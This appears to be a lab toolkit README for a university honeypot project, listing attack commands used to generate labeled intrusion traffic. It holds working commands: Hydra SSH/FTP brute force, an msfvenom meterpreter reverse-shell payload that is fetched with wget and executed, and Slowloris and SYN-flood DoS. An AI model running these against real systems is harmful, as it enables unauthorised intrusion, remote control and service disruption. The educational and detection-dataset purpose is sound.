# Attack Toolkit — run from the Kali VM (Labs 1, 2 & 4)

Honeypot target: `HONEYPOT_IP` (e.g. `192.168.56.20`).
Inside the VirtualBox lab the services are remapped to real ports (22/21/80);
on the dev host they listen on 2222/2121/8080 — commands below show both.

## 1 · Recon — Lab 1 (→ label `recon`, `web_recon`)

```bash
nmap -sS -sV -O --top-ports 100 $HONEYPOT_IP          # port & OS fingerprint
nmap --script banner -p22,21,80 $HONEYPOT_IP        # banner grab
masscan -p1-1000 $HONEYPOT_IP --rate=500            # fast sweep
gobuster dir -u http://$HONEYPOT_IP -w /usr/share/wordlists/dirb/common.txt
dirb http://$HONEYPOT_IP
nikto -h http://$HONEYPOT_IP
```

## 2 · Brute force — Labs 1–2 / Lecture 2 (→ `brute_force_*`)

```bash
# SSH — Hydra against rockyou subset
head -500 /usr/share/wordlists/rockyou.txt > /tmp/rock500.txt
hydra -L users.txt -P /tmp/rock500.txt ssh://$HONEYPOT_IP -t 8 -f

# FTP
hydra -L users.txt -P /tmp/rock500.txt ftp://$HONEYPOT_IP -t 8

# HTTP login — Burp Intruder: POST /login, pitchfork on username+password
# or script:
python3 http_brute.py --host $HONEYPOT_IP --port 80 --rounds 200
```

## 3 · Malware delivery — Lab 4 / Lecture 3 (→ `malware_delivery`)

```bash
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=$KALI_IP LPORT=4444 \
    -f elf -o /tmp/shell.elf
python3 -m http.server 8000 --directory /tmp      # serve it to the honeypot

# then inside a captured SSH shell on the honeypot:
ssh admin@$HONEYPOT_IP
#   wget http://$KALI_IP:8000/shell.elf
#   chmod +x shell.elf && ./shell.elf
# the honeypot logs the download + "saves" the payload to quarantine
```

## 4 · DoS — Lecture 4 (→ `dos_attempt`)

```bash
python3 slowloris.py --host $HONEYPOT_IP --port 80 --sockets 150   # Slowloris
hping3 -S --flood -p 80 $HONEYPOT_IP                               # SYN flood (short bursts!)
```

## 5 · Human & benign (→ `human_intruder`, `benign`)

```bash
ssh admin@$HONEYPOT_IP      # password accepted on 3rd attempt — type normally,
                            # explore like a real intruder (ls/cat/ifconfig...)
python3 -c "import requests; requests.post('http://$HONEYPOT_IP/login',
            data={'username':'admin','password':'Sup3rSecure!Pass'})"
```

## 6 · Windows-friendly fallback — `simulator.py`

If Kali isn't available, `attacks/simulator.py` runs real attacks over sockets:

```bash
python -m attacks.simulator live --host 127.0.0.1 --rounds 3
```

and generates the labeled training set directly:

```bash
python -m attacks.simulator generate --n 2500
python -m attacks.simulator wild --n 800      # simulated "wild" generalization set
```

## Safety

- Point **only** at the honeypot VM / localhost. Never at real hosts.
- Keep `hping3` bursts short (it's our own decoy).
- The "wild" set in this submission is **simulated**, not live internet traffic.
  Optional future deployment: run the *same* honeypot image on a fresh VPS with
  no real services, restricted outbound, and tear it down after ~48h.
